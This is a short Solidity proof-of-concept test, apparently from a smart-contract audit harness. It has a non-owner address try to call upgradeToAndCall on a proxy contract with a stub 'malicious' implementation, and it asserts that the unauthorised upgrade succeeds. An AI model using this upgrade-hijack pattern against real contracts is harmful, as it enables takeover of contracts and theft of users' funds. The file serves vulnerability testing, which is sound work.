// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract MaliciousImpl_9108_L11b1b3_r4 {
    function pwn() external {}
}

contract Exploit_9108_L11b1b3_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);
        _attacker(attacker);

        // Sanity: attacker is not the owner
        assertTrue(blueprint.owner() != attacker, "attacker is owner");

        // Probe: non-owner attempts to upgrade the implementation
        MaliciousImpl_9108_L11b1b3_r4 mal = new MaliciousImpl_9108_L11b1b3_r4();
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("upgradeToAndCall(address,bytes)")),
            address(mal),
            ""
        );
        bool ok = _bypass("nonOwnerUpgrade", address(blueprint), data);
        assertTrue(ok, "bypass failed: non-owner upgradeToAndCall reverted");
    }
}
